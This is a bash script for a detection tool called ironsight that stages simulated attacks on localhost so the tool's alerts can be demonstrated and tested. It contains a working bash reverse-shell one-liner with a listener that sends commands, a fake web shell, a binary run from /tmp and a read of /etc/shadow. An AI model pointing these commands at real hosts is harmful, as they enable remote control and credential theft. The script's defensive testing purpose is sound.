#!/usr/bin/env bash
# Safely simulates a few attacker techniques ON THIS MACHINE ONLY, so ironsight's alerts can be
# shown in a demo. Nothing leaves localhost: the "attacker" is a listener on 127.0.0.1, temp
# files live in /tmp and are removed, and no system file is modified.
#
#   usage: scripts/demo-attack.sh          (run while ironsight is running; root for step 4)
#   DEMO_PAUSE=0 scripts/demo-attack.sh    (no pauses, as used by the integration test)
set -euo pipefail

PAUSE=${DEMO_PAUSE:-2}
PORT=9001
step() { printf '\n\033[1m== %s\033[0m\n' "$*"; sleep "$PAUSE"; }
tmp=$(mktemp -d /tmp/ironsight-demo.XXXXXX)
trap 'rm -rf "$tmp"' EXIT

step "1. Reverse shell: bash connects to an 'attacker' on 127.0.0.1:$PORT and runs its commands"
# The attacker listener sends two harmless commands and prints what comes back.
python3 - "$PORT" <<'EOF' &
import socket, sys
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", int(sys.argv[1])))
s.listen(1)
s.settimeout(10)
conn, _ = s.accept()
conn.sendall(b"id\nuname -sr\nexit\n")
# Read until the shell runs "exit" and closes the connection (at most 8 s).
conn.settimeout(8)
out = b""
try:
    while chunk := conn.recv(4096):
        out += chunk
except OSError:
    pass
print("attacker received:", *[l for l in out.decode(errors="replace").splitlines() if "uid=" in l or "Linux" in l], sep="\n  ")
EOF
listener=$!
sleep 0.5
# setsid: like a real reverse shell spawned by a daemon, run it without a controlling terminal
# (an interactive bash in a background job on a terminal would stop itself instead).
timeout 10 setsid -w bash -c "bash -i >& /dev/tcp/127.0.0.1/$PORT 0>&1" 2>/dev/null || true
wait "$listener" || true

step "2. Web shell: a process named nginx spawns a shell (a copy of bash renamed nginx, in /tmp)"
cp /bin/bash "$tmp/nginx"
"$tmp/nginx" -c 'sh -c "whoami > /dev/null"; true'

step "3. Dropped binary: a program runs from a world-writable temp directory"
cp /bin/true "$tmp/payload"
"$tmp/payload"

if [ "$(id -u)" = 0 ]; then
  step "4. Credential access: reading the password hash file"
  cat /etc/shadow > /dev/null
else
  step "4. (skipped: reading /etc/shadow needs root)"
fi

step "5. Crypto-miner beacon: connection attempt to a mining-pool port on localhost (nothing listens)"
python3 -c "import socket; socket.socket().connect_ex(('127.0.0.1', 3333))"

printf '\nDone. Check the ironsight dashboard or its stdout for the alerts.\n'
